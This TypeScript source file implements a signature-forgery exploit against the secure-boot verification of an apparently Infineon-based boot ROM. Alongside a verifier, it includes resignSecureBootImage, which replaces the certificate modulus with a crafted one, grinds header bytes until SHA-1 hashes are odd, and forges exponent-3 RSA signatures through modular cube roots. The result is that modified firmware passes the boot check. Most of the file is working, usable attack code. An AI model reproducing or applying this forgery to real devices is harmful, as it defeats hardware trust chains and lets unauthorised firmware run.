// Big thanks Alula for Infineon boot signature exploit ❤️
import {
	constants,
	createHash,
	createPublicKey,
	publicDecrypt,
	verify,
} from "node:crypto";

const MAX_IMAGE_SIZE = 0x4000;
const HEADER_SIZE = 0x2C;
const CERT_HEADER_SIZE = 0x18;
const IMAGE_SIGNATURE_METADATA_SIZE = 8;
const BOOT_MAGIC = 0x5548696C;
const ROOT_MODULUS = Buffer.from(
	"2705fc370af1835fb2cf7408b143f30b3c3735a70c2a97fa685137ff50d27614" +
	"1d1edcfdbe55f3f6943667a5c0fe85295ae7a11038bd88edc1f070a9846fad3a" +
	"72e9901f757f82a630ebdcfe2ff2b95e17bf4bf3ba9c0e7a25c9625599847316" +
	"b1225fd2fc9bce44b7552dc583d5145326c0188f20e247c1c498ed26df601ff4" +
	"62cd299ebc9ccf74136a82e3ef350075d2b49b78cbed10261d1856441bdd6da4" +
	"04260beef3a57c955e3cf71da9015b4bc14e54414a02cecec80d710ec72fe0d3" +
	"c74403347828cb0ec0ea5d113787d19fe5cee26d5ac1a90646569ca3dd7cf2ae" +
	"31fbefed35d03a783f6c93d5f319d3e450f5ebec4e17c7549d32c1b8b832efcb",
	"hex",
).reverse();

const ROOT_KEY = createRsaPublicKey(ROOT_MODULUS, Buffer.from([3]));

const PAYLOAD_MODULUS = Buffer.from(
	"2323232323232323616c756c6123232323232323232323232323232323232323" +
	"2323232323232323232323232323232323232323232323232323232323232323" +
	"2323232323232323232323232323232323232323232323232323232323232323" +
	"2323232323232323232323232323232323232323232323232323232323232323" +
	"2323232323232323232323232323232323232323232323232323232323232323" +
	"2323232323232323232323232323232323232323232323232323232323232323" +
	"2323232323232323232323232323232323232323232323232323232323232323" +
	"23232323232323232323232323232323232323232323232323232323232323ff",
	"hex",
);

export class SecureBootVerificationError extends Error {}

export interface SecureBootResignResult {
	metadataHash: string;
	payloadHash: string;
	nFlashBits: number;
}

interface SecureBootVerificationOptions {
	cpu?: number;
	app?: number;
	platform?: number;
	weak?: boolean;
}

export function verifySecureBootImage(image: Buffer, options?: SecureBootVerificationOptions): void {
	if (image.length < HEADER_SIZE)
		throw new SecureBootVerificationError("Truncated image header");

	const magic = image.readUInt32LE(0x04);
	const bootMode = image.readUInt32LE(0x0c);
	if (magic !== BOOT_MAGIC || bootMode === 0 || bootMode === 0xffffffff)
		throw new SecureBootVerificationError("Invalid boot magic or mode");

	const size = image.readUInt32LE(0x10);
	if (size < HEADER_SIZE || size > Math.min(image.length, MAX_IMAGE_SIZE))
		throw new SecureBootVerificationError("Invalid image size");

	const certOffset = image.readUInt32LE(0x14);
	if (certOffset < HEADER_SIZE || certOffset > size - CERT_HEADER_SIZE - ROOT_MODULUS.length)
		throw new SecureBootVerificationError("Invalid certificate offset");

	const keyBits = image.readUInt32LE(certOffset + 0x10);
	if (keyBits === 0 || keyBits > ROOT_MODULUS.length * 8 || keyBits % 8 !== 0)
		throw new SecureBootVerificationError("Invalid certificate key size");

	const keySize = keyBits / 8;
	const keyStart = certOffset + CERT_HEADER_SIZE;
	const certEnd = keyStart + keySize;
	const certSignatureEnd = certEnd + ROOT_MODULUS.length;
	const signatureOffset = image.readUInt32LE(0x28);
	if (certSignatureEnd > size || signatureOffset + keySize !== size)
		throw new SecureBootVerificationError("Invalid signature layout");

	const chipId = image.readUInt32LE(certOffset + 0x04);
	const cpuCode = image.readUInt32LE(certOffset + 0x08);
	if (options?.cpu !== undefined && chipId !== options.cpu)
		throw new SecureBootVerificationError("Certificate does not match the CPU");
	if (options?.platform !== undefined && cpuCode !== options.platform)
		throw new SecureBootVerificationError("Certificate does not match the CPU");

	const appCode = image.readUInt32LE(certOffset + 0x0c);
	if (options?.app !== undefined && appCode !== 0x0a00 + options.app)
		throw new SecureBootVerificationError("Certificate does not match the application platform");

	const certSignature = Buffer.from(image.subarray(certEnd, certSignatureEnd)).reverse();
	if (certSignature.compare(ROOT_MODULUS) >= 0)
		throw new SecureBootVerificationError("Invalid RSA parameters");

	if (options?.weak) {
		const certBody = image.subarray(certOffset, certEnd);
		const certDigest = createHash("sha1").update(certBody).digest();
		const rootModulusBE = Buffer.from(ROOT_MODULUS).reverse();
		const certBlock = recoverSignatureBlock(certSignature, rootModulusBE, 3);
		if (!certBlock.subarray(-20).equals(certDigest))
			throw new SecureBootVerificationError("Invalid certificate signature");
	} else {
		if (!verify("sha1", image.subarray(certOffset, certEnd), ROOT_KEY, certSignature))
			throw new SecureBootVerificationError("Invalid certificate signature");
	}

	const montgomeryOffset = image.readUInt32LE(0x20);
	if (montgomeryOffset + keySize > size)
		throw new SecureBootVerificationError("Invalid Montgomery parameter offset");

	const modulus = Buffer.from(image.subarray(keyStart, certEnd)).reverse();
	const modulusValue = BigInt(`0x${modulus.toString("hex")}`);
	const r2 = Buffer.from(image.subarray(montgomeryOffset, montgomeryOffset + keySize)).reverse();
	const montgomeryR2 = BigInt(`0x${r2.toString("hex")}`);
	if (modulusValue <= 1n || (1n << BigInt(2 * keyBits)) % modulusValue !== montgomeryR2)
		throw new SecureBootVerificationError("Invalid Montgomery parameter");

	const exponent = image.readUInt32LE(certOffset + 0x14);
	const imageSignature = Buffer.from(image.subarray(signatureOffset, size)).reverse();
	if (imageSignature.compare(modulus) >= 0 || modulusValue % 2n === 0n || exponent < 3 || exponent % 2 === 0)
		throw new SecureBootVerificationError("Invalid RSA parameters");

	const imageBlock = recoverSignatureBlock(imageSignature, modulus, exponent);
	const imageDigest = createHash("sha1")
		.update(image.subarray(0, signatureOffset))
		.digest();

	if (options?.weak) {
		if (!imageBlock.subarray(-20).equals(imageDigest))
			throw new SecureBootVerificationError("Invalid image signature");
	} else {
		const imagePrefixSize = imageBlock.length - IMAGE_SIGNATURE_METADATA_SIZE - imageDigest.length;
		if (imagePrefixSize < 11)
			throw new SecureBootVerificationError("Unrecognized image signature encoding");

		const imagePrefix = Buffer.alloc(imagePrefixSize, 0xff);
		imagePrefix[0] = 0;
		imagePrefix[1] = 2;
		imagePrefix[imagePrefixSize - 1] = 0;

		if (!imageBlock.subarray(0, imagePrefixSize).equals(imagePrefix))
			throw new SecureBootVerificationError("Unrecognized image signature encoding");

		if (!imageBlock.subarray(-imageDigest.length).equals(imageDigest))
			throw new SecureBootVerificationError("Invalid image signature");
	}
}

function assertForgeWorks(modulus: Buffer): void {
	const modulusValue = fromBytesBE(Buffer.from(modulus).reverse());
	if ((1n << 480n) >= modulusValue)
		throw new SecureBootVerificationError(
			"modulus too small for 160-bit cube-root forgery (need s^3 < N)"
		);
}

export function resignSecureBootImage(image: Buffer): Buffer {
	if (image.subarray(0x3c, 0x40).toString("latin1") !== "CJKT")
		throw new SecureBootVerificationError("no CJKT!");
	if (image.subarray(0x04, 0x08).toString("latin1") !== "liHU")
		throw new SecureBootVerificationError("no liHU! is it not a secure boot payload?");

	const signedSize = image.readUInt32LE(0x10);
	const certOffset = image.readUInt32LE(0x14);   // == metadataOff
	const r2Off = image.readUInt32LE(0x20);
	const signatureOffset = image.readUInt32LE(0x28);

	if (signatureOffset + 0x100 !== signedSize)
		throw new SecureBootVerificationError("sig_off + 0x100 != secure_signed");
	if (certOffset > signedSize - 0x118)
		throw new SecureBootVerificationError("cert/metadata oob");

	// forgeSignature relies on s^3 < N; assert for both moduli we use.
	assertForgeWorks(ROOT_MODULUS);
	assertForgeWorks(PAYLOAD_MODULUS);

	// 1) Build new certificate body: keep header, swap modulus to PAYLOAD_MODULUS.
	const certHeader = image.subarray(certOffset, certOffset + 0x18);
	const certBody = Buffer.concat([certHeader, PAYLOAD_MODULUS]);

	// Tweak header bytes 0..3 (version) until cert hash is odd.
	makeHashOdd(certBody, [0, 1, 2, 3], () => sha1(certBody));

	const certHash = sha1(certBody);
	const forgedCertSig = forgeSignature(certHash);

	// 2) R² must match the NEW modulus (PAYLOAD_MODULUS), because Boot ROM will
	//    read the modulus from the (rewritten) certificate.
	const nInt = fromBytesLE(PAYLOAD_MODULUS);
	const r2 = toBytesLE(modPow(2n, 4096n, nInt), 256);

	const newImage = Buffer.from(image);
	certBody.copy(newImage, certOffset);
	forgedCertSig.copy(newImage, certOffset + 0x118);
	r2.copy(newImage, r2Off);

	// 3) Payload signature: forge via s^3 ≡ reversed(sha1(payload)) mod 2^160.
	makeHashOdd(
		newImage,
		[0x24, 0x25, 0x26, 0x27, 0x2c, 0x2d, 0x2e, 0x2f],
		() => sha1(newImage.subarray(0, signatureOffset)),
	);

	const payloadHash = sha1(newImage.subarray(0, signatureOffset));
	const forgedPayloadSig = forgeSignature(payloadHash);
	forgedPayloadSig.copy(newImage, signatureOffset);

	return newImage;
}

function createRsaPublicKey(modulus: Buffer, exponent: Buffer) {
	return createPublicKey({
		format: "jwk",
		key: { kty: "RSA", n: modulus.toString("base64url"), e: exponent.toString("base64url") },
	});
}

function recoverSignatureBlock(signature: Buffer, modulus: Buffer, exponent: number) {
	const modulusStart = modulus.findIndex((byte) => byte !== 0);
	const exponentBytes = Buffer.alloc(4);
	exponentBytes.writeUInt32BE(exponent);
	const exponentStart = exponentBytes.findIndex((byte) => byte !== 0);
	const key = createRsaPublicKey(
		modulus.subarray(modulusStart),
		exponentBytes.subarray(exponentStart),
	);
	const block = publicDecrypt({ key, padding: constants.RSA_NO_PADDING }, signature.subarray(modulusStart));
	return modulusStart === 0 ? block : Buffer.concat([Buffer.alloc(modulusStart), block]);
}

function modPow(base: bigint, exp: bigint, mod: bigint): bigint {
	let result = 1n;
	base %= mod;
	while (exp > 0n) {
		if (exp & 1n) result = (result * base) % mod;
		base = (base * base) % mod;
		exp >>= 1n;
	}
	return result;
}

function modInverse(a: bigint, m: bigint): bigint {
	let [oldR, r] = [a, m];
	let [oldS, s] = [1n, 0n];
	while (r !== 0n) {
		const q = oldR / r;
		[oldR, r] = [r, oldR - q * r];
		[oldS, s] = [s, oldS - q * s];
	}
	if (oldR !== 1n) throw new Error("no modular inverse");
	return ((oldS % m) + m) % m;
}

function toBytesLE(value: bigint, length: number): Buffer {
	const buf = Buffer.alloc(length, 0);
	let v = value;
	for (let i = 0; i < length && v > 0n; i++) {
		buf[i] = Number(v & 0xffn);
		v >>= 8n;
	}
	return buf;
}

function fromBytesLE(buf: Buffer): bigint {
	let result = 0n;
	for (let i = buf.length - 1; i >= 0; i--) {
		result = (result << 8n) | BigInt(buf[i]);
	}
	return result;
}

function fromBytesBE(buf: Buffer): bigint {
	let result = 0n;
	for (let i = 0; i < buf.length; i++) {
		result = (result << 8n) | BigInt(buf[i]);
	}
	return result;
}

function sha1(data: Buffer): Buffer {
	return createHash("sha1").update(data).digest();
}

/** Solves s^3 ≡ hash (mod 2^160); returns a 256-byte signature (LE). */
function forgeSignature(hash: Buffer): Buffer {
	const targetInt = fromBytesBE(hash);
	if (targetInt % 2n === 0n)
		throw new SecureBootVerificationError("target must be odd for modular cube root to exist");
	const mask160 = (1n << 160n) - 1n;
	const target160 = targetInt & mask160;

	const d = modInverse(3n, 1n << 159n);
	const s = modPow(target160, d, 1n << 160n);
	if ((modPow(s, 3n, 1n << 160n) & mask160) !== target160)
		throw new SecureBootVerificationError("cube root assertion failed");
	return toBytesLE(s, 256);
}

/**
 * Tries bytes in `offsets` until SHA-1 of the block is odd.
 * Required because forgeSignature only works with an odd hash.
 */
function makeHashOdd(block: Buffer, offsets: number[], hashInput: () => Buffer): void {
	for (const off of offsets) {
		const orig = block[off];
		let done = false;
		for (let i = 0; i < 256; i++) {
			block[off] = i;
			const h = hashInput();
			if (h[h.length - 1] % 2 === 1) {
				done = true;
				break;
			}
		}
		if (!done) {
			block[off] = orig;
			throw new SecureBootVerificationError("could not make hash odd");
		}
	}
}
